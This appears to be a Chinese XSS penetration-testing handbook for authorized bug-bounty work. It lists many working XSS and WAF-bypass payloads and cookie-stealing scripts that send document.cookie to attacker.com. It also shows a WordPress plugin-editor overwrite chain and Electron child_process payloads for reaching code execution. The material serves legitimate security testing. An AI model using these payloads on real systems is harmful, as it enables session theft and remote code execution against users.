> 短表「XSS → RCE」「自定义协议 → RCE」用标题搜。英文附件 / polyglot 百科已砍；冷门事件和特权上下文仍留。
> **下面这些 payload 只是加速，不是清单。** 现场按上下文自己选、自己变；表上没有的编码/事件/标签照样打。禁止只轮询本节收过的那几条。  
> 新增 §0-§6 来自 class01 `xss-test` / class02 `advanced-xss` / class04 `xss` 库整理；来源方实测标转述，未逐条复测。

## 一、原有知识库

# XSS 测试手册

## 0. 三条前提 + 证据纪律（先过这关）

| 前提 | 判据 | 不成立时 |
|---|---|---|
| **A 响应被浏览器当 HTML** | 看**响应头 `Content-Type`**（`text/html` / `application/xhtml+xml`），不是看 body | `application/json` / `text/plain` → 不执行；转 §1 或 DOM |
| **B 反射点未转义/能闭合** | 看输出上下文（§2），实体编码/白名单过滤是否生效 | 换上下文/换错误分支；转存储/DOM |
| **C URL 可直接导航** | 地址栏 / `window.open` 能打开；只被 `fetch`/XHR 消费不算 | 转 DOM XSS；**XHR 复现永远测不出这段** |

> 只有 **A+B+C** 同时成立才是反射 XSS。`nosniff` 不阻断“服务端自己声明 `text/html`”，它只禁浏览器嗅探。  
> 存储型必须证明“写入者 ≠ 触发者”；DOM 型必须指出 **source + sink**；Self-XSS 不报。  
> 证明优先 `document.title` / DOM 标记 / `alert(document.domain)`；不弹 `alert(1)`、不把真实用户 Cookie/Token 外带到第三方；只在自己测试号验证读取。

## XSS 类型判断

| 类型 | 特征 |
|------|------|
| 存储型 | payload 存入数据库，他人访问触发 |
| 反射型 | payload 在 URL 参数中，需诱导点击 |
| DOM 型 | 纯前端处理，不经过服务端 |

打穿了按 `vuln-report-format` 定级，不按存储/反射/DOM 抬级。

---

## 常见注入点

```
搜索框 → 搜索结果页面
评论/留言区
个人资料（昵称、签名、简介）
文件名（上传后展示）
404/错误页面（显示 URL 参数）
消息通知内容
客服聊天
富文本编辑器
Git / 文档站的 README、Wiki、议题、MR 描述（网页和桌面客户端都测，见 §8 XSS→RCE）
桌面客户端自定义协议（scheme 参数带 url / open / openUrl / webview，见 §8 自定义协议→RCE）
回跳参数 backUrl / returnUrl / redirect / next（javascript: 或 javascript%3A + document.write(document.cookie)）
富文本 / BBCode / wiki（`[p]` `[[p]]` `[div]` 转 HTML 时属性跟上；页面有 Layui/animate.css 就挂现成动画 class + onanimationstart）
```

---

## 1. JSON Content-Type 混淆 → 反射 XSS

> 浏览器是否解析 HTML 由**响应头 `Content-Type`** 决定，与 body 无关。`application/json` 原样反射也不执行；但部分服务端在异常/校验/WAF 分支返回 `text/html` 错误页，同一份反射内容就被当 HTML 解析。

**脏数据（逐个试，每次只改一个变量）：**

| 类别 | 值 | 期望分支 |
|---|---|---|
| 引号/转义 | `'` `"` `` ` `` `\` | SQL/JSON 解析异常 → 框架错误页 |
| 尖括号/编码 | `<` `>` `%3c` `%3e` | 校验失败/WAF → 错误页 |
| 控制符 | `%00` `%0a` `%0d` `%09` | 截断/换行 → 默认分支 |
| 类型混淆 | 数字位填字符串、数组位填对象、bool 位填字符串 | 反序列化/类型异常 |
| 结构破坏 | 畸形 JSON、多余逗号、重复键、截断 | JSON 解析异常 |
| 缺参/多参 | 去掉必填、塞未知参 | 参数校验失败 |
| 请求形态 | GET↔POST、改请求 `Content-Type`、`Accept: text/html` | 内容协商/路由分支 |
| 长度/编码 | 超长串、全角、双重编码、UTF-16 | 规范化差异 |

**判别（盯响应头，不盯 body）：**
1. baseline：正常请求，记 `Content-Type`（通常 `application/json`）。
2. 逐个脏数据，看 `Content-Type` 是否变 `text/html`；**这是核心信号**。
3. 变 html 后，看注入的 HTML/JS 是否原样出现（未被实体转义）。
4. **真机导航**到构造 URL（不能 XHR），用 `document.title` 标记确认执行。
5. 被转义 → 换上下文闭合（§2）或换脏数据走另一个错误页。

**假点：** 只变 `text/plain`（不解析）；仍是 JSON；错误页转义；接口只能 XHR、不能导航；变 html 但只是通用拦截页/首页、不反射你的串；服务端声明 json + `nosniff`（此时无嗅探空间，但若声明 html 则 `nosniff` 不阻断）。

**附加价值：** Content-Type 变化 = “输入走进不同代码路径”的强信号；即使没出 XSS，也可转注入（错误页带 SQL/ORM）、信息泄露（栈/路径/版本）、参数校验绕过。  
**边缘页增量：** WAF 403 页回显 `X-Forwarded-For`、404 页回显 `Host` 且未转义时，可直接打 `text/html` 错误页；需代理链路/日志后台复用同模板才成立，不要写成“直接可打”。

---

## 2. 反射点 / 输出上下文矩阵

**先找反射点（按命中率）：** 搜索 `q/keyword/searchKey` → 错误/校验页 → 回跳 `returnUrl/callback/redirect` → 文件名/上传回显 → 头反射（Referer/XFF/UA，进日志后台/审计页）→ 路径参数/404 页 → 分页/排序 → 分享卡片/预览/报表标题。

| 输出上下文 | 最小闭合 |
|---|---|
| HTML 文本节点 | `<script>alert(1)</script>` / `<img src=x onerror=alert(1)>` |
| 双引号属性 | `"><img src=x onerror=alert(1)>` |
| 单引号属性 | `'><img src=x onerror=alert(1)>` |
| 无引号属性 | `onmouseover=alert(1)` / `><img src=x onerror=alert(1)>` |
| JS 字符串 `'…'` | `';alert(1);//` / `'-alert(1)-'` |
| JS 字符串 `"…"` | `";alert(1);//` |
| `<script>` 内 | `</script><img src=x onerror=alert(1)>` |
| URL/href/src | `javascript:alert(1)`（现代浏览器对导航有限制，按现场） |
| CSS | `}</style><img src=x onerror=alert(1)>` |

> 先定上下文，再选最小闭合；不要一上来喷全套字典。回显截断时用最短形式（`<svg onload=alert(1)>`）。

---

## 基础 Payload

```html
<!-- 基础验证 -->
<script>alert(1)</script>
<script>alert(document.domain)</script>

<!-- 无 script 标签 -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<details open ontoggle=alert(1)>

<!-- 属性注入（闭合属性）-->
" onmouseover="alert(1)
' onmouseover='alert(1)
"><img src=x onerror=alert(1)>
```

---

## WAF 绕过 Payload

```html
<!-- 大小写 -->
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=X ONERROR=alert(1)>

<!-- 事件多样化 -->
<body onpageshow=alert(1)>
<input autofocus onfocus=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>

<!-- 冷门自动事件：onerror/onload 被剥时用。未知标签也能挂。内联作用域里 cookie 就是 document.cookie -->
<c2xh oncontentvisibilityautostatechange=a=alert,a(cookie) style=display:block;content-visibility:auto>
<!-- 未知标签被剥时换 input；只要 content-visibility:auto，不必 display:block -->
<input style=content-visibility:auto oncontentvisibilityautostatechange="alert(1)">
<!-- Popover：style 被剥时换这条。要点一下按钮。内联 URL 就是 document.URL -->
<button popovertarget=x>Click me</button><c2xl onbeforetoggle=a=alert,a(URL) popover id=x>Go</c2xl>

<!-- 编码 -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">
<a href="javascript:\u0061lert(1)">click</a>

<!-- 注释分割 -->
<scr<!--注释-->ipt>alert(1)</scr<!--注释-->ipt>

<!-- 使用反引号 -->
<img src=`x` onerror=alert(1)>
```

---

## Cookie 窃取 Payload

> **SRC 证明：** 优先 `document.title` / DOM 标记；不要外带真实用户 Cookie/Token；只在自己测试号验证读取。下面的回连只作机制示例。

```html
<!-- 发送 Cookie 到攻击者服务器 -->
<script>
new Image().src="https://attacker.com/steal?c="+encodeURIComponent(document.cookie)
</script>

<!-- fetch 版本（更可靠） -->
<script>
fetch("https://attacker.com/steal",{method:"POST",body:document.cookie})
</script>

<!-- SRC 验证（无需真实接收，用 dnslog 即可）-->
<script>
document.write('<img src="http://'+document.cookie.split(';')[0].split('=')[1]+'.your-dnslog.cn">')
</script>
```

---

## DOM XSS 查找

```javascript
// 搜索危险接收点
search_in_sources("innerHTML")
search_in_sources("document.write")
search_in_sources("eval(")
search_in_sources("location.hash")
search_in_sources("location.search")

// 常见 DOM XSS 源
document.location.hash    // #后面的内容
document.location.search  // ?后面的参数
document.referrer
window.name
postMessage
```

### DOM sink / source 对照

| Sink | 说明 |
|---|---|
| `innerHTML` / `outerHTML` / `insertAdjacentHTML` | 最常见； sanitizer 缺失即执行 |
| `document.write` / `document.writeln` | 反射/第三方脚本常用 |
| `eval` / `Function` / `setTimeout("...")` / `setInterval("...")` | 字符串进执行器 |
| `location.href/assign/replace`、`window.open` | `javascript:`/`data:` 导航 |
| jQuery `.html()/.append()/.prepend()/.before()/.after()` | 隐式 innerHTML |
| React `dangerouslySetInnerHTML`、Vue `v-html`、Angular `[innerHTML]` / `bypassSecurityTrustHtml` | 框架显式信任 |

**Source：** `location.hash/search`、`document.referrer`、`window.name`、`postMessage`、`localStorage/sessionStorage`、`document.cookie`、DOM clobbering 的 `id/name`。  
**DOM XSS 必须指出具体 source + sink**；只看到 `innerHTML` 没有可控 source 不算。

### postMessage

页面有 `window.addEventListener('message', ...)` 且未校验 origin / 只做前缀或 `.includes()` 时：

```html
<iframe src="TARGET_URL" onload="frames[0].postMessage('INJECTION','*')"></iframe>
```
- 先看 listener 是否把 `event.data` 写进 `innerHTML`/`eval`/`location`；没有 sink 不算。
- origin 校验只做 `includes('trusted.com')` → 用 `trusted.com.attacker.com` / 子域绕过；只做前缀 → 同形。
- `postMessage` 到 `*` 只证明消息送达，不证明执行。

### DOM Clobbering

页面代码读 `window.config` / `document.x.y` 但未定义时，注入带 `id/name` 的元素可覆盖：

```html
<img id=x>                              <!-- window.x = img -->
<form id=x name=y><input id=z></form>   <!-- document.x.y.z -->
<a id=config href="https://attacker.com/evil.js"></a>
```
> 只有这个被覆盖的值进入 URL/`script.src`/`innerHTML` 等 sink 才算；只覆盖变量不执行 = 假点。

## 3. mXSS / 框架 / Trusted Types

### mXSS（sanitizer 解析 vs 浏览器重解析）

sanitizer 解析一遍 → 输出看似安全 → 赋给 `innerHTML` 时浏览器再解析，树结构变化产生可执行节点。典型：
```html
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;/mglyph&gt;&lt;img src=1 onerror=alert(1)&gt;">
<noscript><style></noscript><img src=x onerror=alert(1)>
```
> 测试法：把 sanitizer 输出真正赋给 `innerHTML`，看实际 DOM 是否与 sanitizer 预期一致；只比对字符串不算。

### 框架

- React：`dangerouslySetInnerHTML`、`href={userInput}`（`javascript:` 不拦）。
- Vue：`v-html`、`:href`/`v-bind:href`（`javascript:`）、动态组件 `is`。
- Angular：`bypassSecurityTrustHtml/Url`、`[innerHTML]`；老 AngularJS 沙箱逃逸仍可打 legacy。
- Next/Nuxt：SSR 返回未转义数据 + `dangerouslySetInnerHTML`；API route 反射。

### Trusted Types

- 找默认 policy / `createHTML: s => s` 直通 / 弱过滤（漏 `onerror`）。
- 非 TT sink：`window.name`、`location.href/hash`、`document.cookie`、`window.open`。
- DOM clobbering 覆盖 `trustedTypes` 检查；只证明能进 sink，不把绕过写成“已执行”。

---

## XSS 证明方式（SRC 要求）

对于 SRC 提交，**禁止使用 alert(1)** 证明危害，应使用：

```javascript
// 证明能读取 Cookie
alert(document.cookie)
// 内联事件里可写成 a=alert,a(cookie) 或 a=alert,a(URL)（作用域就是 document.cookie / document.URL）

// 证明能读取 token（localStorage）
alert(localStorage.getItem('token') || sessionStorage.getItem('token'))

// 证明 domain（证明不是 self-xss）
alert(document.domain)
```

## 4. 存储型：无弹窗验证 + 非 HttpOnly Token

无弹窗载荷（写 DOM 标记，方便读取）：

```html
<img src=x onerror=document.title="XSS_OK_1">
<svg/onload=document.body.setAttribute('data-xss','1')>
```

验证：`document.title` / `document.body.dataset.xss` / 注入节点存在性。

**存储→渲染三件套（缺一不算）：**
1. 写入 1 次（表单/接口，含 payload）  
2. 接口回显原样（JSON 未转义）  
3. 渲染点源码是字符串拼接 + `innerHTML` / `.html()`（grep JS 里 `+ 变量 +` 拼进标签再赋值的位置）

**必须证明“写入者 ≠ 触发者”：** 换账号/无痕会话看到才算；仅自己可见的自助页 = self-XSS。

**升级：** 渲染后读 `document.cookie`；若认证 token 出现在非 HttpOnly Cookie → 可直接窃取，按账号接管/高危写；**只在自己测试号验证读取，不外带真实用户 token**。

假点：仅进 JSON 且前端 `textContent`/转义；引号实体化为 `&quot;` 仍可能执行；仅自己可见且无他人/管理员视图 → 只能算 self-XSS。

---

### 冷门事件 + 内联作用域（onerror/onload 被拦时）

标签名随意（`c2xh` / `c2xl` 这种未知元素也能挂）。内联事件的作用域摸得到 `document`：`cookie` = `document.cookie`，`URL` = `document.URL`。拦 `document` / `alert(1)` 时用 `a=alert,a(cookie)` 或 `a=alert,a(URL)`。

不用点（`style` 还在时）：

```html
<c2xh oncontentvisibilityautostatechange=a=alert,a(cookie) style=display:block;content-visibility:auto>
<input style=content-visibility:auto oncontentvisibilityautostatechange="alert(1)">
```

未知标签被剥就换 `input` / `p`（或其它白名单标签）。`input` 上往往只要 `content-visibility:auto`，不必再写 `display:block`。`alert(1)` 能过就先过；拦了再换 `a=alert,a(cookie)`。

富文本 / BBCode / wiki 若把 `[p]`、`[[p]]`、`[div]` 转成对应 HTML 且属性原样带过去，直接挂在允许的标签上：

```
[[p oncontentvisibilityautostatechange=alert(1) style=content-visibility:auto][/p]]
[div onmousemove=eval.call`${'al\x65rt(1)'}` style=position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999][/div]
```

`onmousemove` 要点/滑鼠标；`position:fixed` 铺满是为了鼠标一动就中。`eval.call\`...\`` 是标签模板调 `eval`；`\x65` 是 `e`，躲开字面 `alert`。自动事件能过就别用这条。

`onerror`/`onload` 被剥、自动事件也不走时，换指针事件 + 把元素撑大，鼠标一进就中（URL 编码常见）：

```
<svg%20id%3dmySvg%20onpointerenter%3da=alert,a(cookie)%20width%3d10000%20height%3d10000></svg>%2F%2F
```

解码即 `<svg id=mySvg onpointerenter=a=alert,a(cookie) width=10000 height=10000></svg>//`。末尾 `//` 注释掉注入点后面的残留。假点：没划进这张超大 svg；标签/事件被剥。

页面已经引入 Layui / animate.css 这类现成动画时，挂库里的 class，用 `onanimationstart` 自动开火，不用自己写 `@keyframes`：

```
[div class=layui-anim-up onanimationstart=javascript:alert(1)][/div]
```

事件处理里写 `javascript:alert(1)` 时，`javascript:` 是 JS 标签（label），后面的 `alert(1)` 照样跑，不是 URL 协议。假点：页面没有这段 CSS；class / 事件被剥；动画没播。

假点：只换标签名、属性被剥；转出来是纯文本；没滑鼠标；`style` 被剥只剩小块要精确悬停；CSP 禁 `eval`。前面的「Life：face」这类只是正文，不是 payload 的一部分。

`style` / `content-visibility` 被剥时换 Popover，要点一下按钮。`popovertarget` 对上 `id`，`onbeforetoggle` 在弹出前开火：

```html
<button popovertarget=x>Click me</button><c2xl onbeforetoggle=a=alert,a(URL) popover id=x>Go</c2xl>
```

Chrome / Edge 优先。Firefox、Safari 这两个 API 经常不响，换别的事件，这条不算死。Popover 那条没点按钮不算打穿。

## 5. Blind / 二阶 / JSONP / 其它入口

### Blind XSS（管理员触发）

所有**当场不回显**的字段都值得打：反馈/工单、注册资料、昵称、UA/Referer、日志、后台审核列表。

```html
"><script>new Image().src='https://your-oob.example/b?m='+encodeURIComponent(document.domain)</script>
```
> 只带 marker/域名，**不外带真实用户 Cookie/Token**；用团队 OOB 或 XSS Hunter，看到回调 + 后台执行即证。  
> 假点：只在自己页面回显；后台不渲染 HTML；CSP 拦；只进日志文本。

### 二阶 XSS

先存 HTML 实体，后续在另一上下文取出不转义：
```html
&lt;svg/onload=alert(1)&gt;
```
看：用户资料 → 管理后台列表；工单 → 导出/报表；评论 → 审核页。**必须证明写入者 ≠ 触发者**。

### JSONP

`callback`/`jsonp` 参数把响应包成 JS；四个认法：① `Content-Type: text/javascript` ② `callback` 原样回显（引号/尖括号） ③ 无 `nosniff` ④ 响应含用户维度字段。  
`?callback=alert(1)//` 能执行即证；有用户字段可直升中危。

### 其它入口

| 入口 | 最小探针 |
|---|---|
| PHP_SELF 路径 | `/page.php/"><svg onload=alert(1)>?x=1` |
| 文件名回显 | 文件名 `"><svg onload=alert(1)>.gif` |
| SVG 上传 | `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>` |
| EXIF/元数据回显 | `exiftool -Artist='"><svg onload=alert(1)>' photo.jpg` |
| XML 响应 | `<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>` |
| 无闭合 script | 页面后面已有 `</script>`：`<script src=data:,alert(1)>` |

> 这些只在对应入口/上下文成立；不反射或不解析 = 假点。

## 6. 证据 / 假点 / 红线

**算成：** 受害上下文真执行（`document.title`/DOM 标记/`alert(document.domain)`）；存储型写入者≠触发者；DOM 型 source+sink 对得上；能读会话/令牌/敏感数据（只在自己测试号验证，不外带真实用户 token）。  
**不算：** Self-XSS；只 XHR 消费不渲染；输出被正确转义；`textContent`/安全 sink；CSP 有效且不可绕；沙箱 iframe 无主站身份；仅自己可见；只反射原文；`alert(1)` 自娱。

**红线：** 不弹 `alert(1)` 当证明；不把真实用户 Cookie/Token 外带到第三方；不写破坏性 payload、不改数据、不反弹 shell；只在自己测试号/授权样本验证。  
**报告：** 落不落只认 `vuln-report-format`；XSS 定级看最终影响（会话/接管/后台/数据），不按反射/存储/DOM 抬级；CSP 单独不交。

## 7. XSS → RCE / 自定义协议（短表有指针）

### XSS → RCE（特权上下文，和上面偷 Cookie 是同一条链的升级）

存储/反射 XSS 打穿之后，或 Electron 自己把外站页拉进特权窗之后，问的是：**这段 JS 跑在谁的进程里**。网页里只是会话；落到能写插件、能调本机桥的地方才是 RCE。下面几条是同一类，不是互斥。

**网页后台（WordPress 等）**：管理员会话 + 能改插件/主题的编辑器。Hello Dolly 只是现成文件，别的可写入口一样打。

```javascript
p = '/wp-admin/plugin-editor.php?';
q = 'file=hello.php';
s = '<?php echo "XSS_RCE_OK"; ?>';
a = new XMLHttpRequest();
a.open('GET', p+q, 0); a.send();
$ = '_wpnonce=' + /nonce" value="([^"]*?)"/.exec(a.responseText)[1] +
    '&newcontent=' + encodeURIComponent(s) + '&action=update&' + q;
b = new XMLHttpRequest();
b.open('POST', p+q, 1);
b.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
b.send($);
b.onreadystatechange = function(){ if(this.readyState==4) fetch('/wp-content/plugins/hello.php'); }
```

> 只写标记/id 证明代码执行；不反弹 shell、不写 webshell、不落持久化后门。

**桌面客户端（CEF / Electron / 企业 Git GUI）**：有 node 桥 / `nodeIntegration` / `enableRemoteModule` / 暴露的 `Buffer`·`require`·`child_process`，页面里的 JS 就在本机进程里跑。payload 按现场选（自动跳转、外链、事件、远程页），**不要死抄某一种 gadget**。沙箱死了 → 当普通存储 XSS 继续打网页，不宣布这条死。

投递 1（存储 XSS）：README、议题、评论里存的 HTML，客户端当网页渲。组员/邀请接口若只认数字 `user_id`，递增拉人即可（就是 `idor-test.md` 里已有的顺序 ID + 批量写）。对方克隆列表若不隔离，你的仓会出现在他客户端里，打开 README 即触发。拉人本身不是洞的主体，主体仍是客户端把 HTML 渲成了特权 XSS。

### 自定义协议 → RCE（短表有指针）

投递 2（自定义协议，不必先有存储 XSS）：客户端注册了自己的 scheme。macOS 看 `Info.plist` 的 `CFBundleURLSchemes`，Windows 看安装时写的协议，包里的 JS 搜 `setAsDefaultProtocolClient` / `open-url` / `second-instance`。协议参数里出现 `url`、`urlType`、`open`、`openUrl`、`webview`，就试把外站地址塞进去。两种常见形态（字段名跟现场走，不要死抄）：

- JSON：`scheme://app/open?params={"url":"http://attacker","urlType":1}`
- 扁平：`scheme://openUrl?url=http://attacker/exp.html`

浏览器地址栏或任意 `href` 打开，系统会问「要打开该应用吗」——对方点一次就算合理交互，不需要中间人。

攻击页先探桥，再弹计算器。不要因为 Electron 18+ 或没有 `remote` 就停。顺序：`typeof process` → `typeof require`（`require.toString()` 含 `native` 才当真）→ `window.require` → 没有再看预加载桥 / `window.electron.ipcRenderer`。`require` 能直接 `child_process` 就用它；只有老窗口才走：

```
const {remote} = require('electron');
remote.require('child_process').exec('open -a Calculator');
```

Windows 把命令换成 `calc`。预加载只露了 `ipcRenderer`、调不了命令 → 这条桥没打穿，别写成 RCE。

算成：本机弹出计算器 / 执行了你指定的无害命令。只在浏览器 alert、客户端不渲、只弹「打开应用」但不加载外站、或跳了但没执行 → 停在调起/存储 XSS，别写成 RCE。协议只开自家域、`require` 和 `remote` 都没有 → 这条投递到此为止，改打投递 1 或网页面。
